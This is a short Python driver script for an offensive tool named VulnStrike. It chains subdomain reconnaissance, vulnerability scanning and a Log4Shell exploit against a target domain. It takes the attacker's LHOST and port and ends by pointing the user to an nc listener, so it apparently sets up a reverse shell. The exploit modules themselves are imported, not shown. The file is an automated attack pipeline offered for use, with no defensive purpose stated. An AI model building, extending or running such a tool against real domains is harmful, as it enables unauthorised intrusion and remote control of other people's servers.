#!/usr/bin/env python3
import argparse
import sys

from modules.banner import banner
from modules.recon import subdomain_enum
from modules.scan import scan_vulns
from modules.exploit import exploit_log4shell
from modules.report import generate_html_report

def main():
    print(banner())

    parser = argparse.ArgumentParser(description="VulnStrike v1.0 - by mylo")
    parser.add_argument("-d", "--domain", required=True, help="Target domain")
    parser.add_argument("--lhost", required=True, help="Your IP")
    parser.add_argument("--lport", type=int, default=4444, help="Listening port")

    args = parser.parse_args()

    print(f"[+] Target → {args.domain}")
    print(f"[+] LHOST  → {args.lhost}:{args.lport}\n")

    # 1. Recon
    recon_path = subdomain_enum(args.domain)

    # 2. Scan
    scan_vulns(args.domain, recon_path)

    # 3. Exploit
    exploit_log4shell(recon_path, args.lhost, args.lport)

    # 4. HTML Report
    generate_html_report(args.domain, recon_path)

    print("\n\033[91m[+] VulnStrike v1.0 completed – check results/ folder & nc listener!\033[0m")

if __name__ == "__main__":
    main()
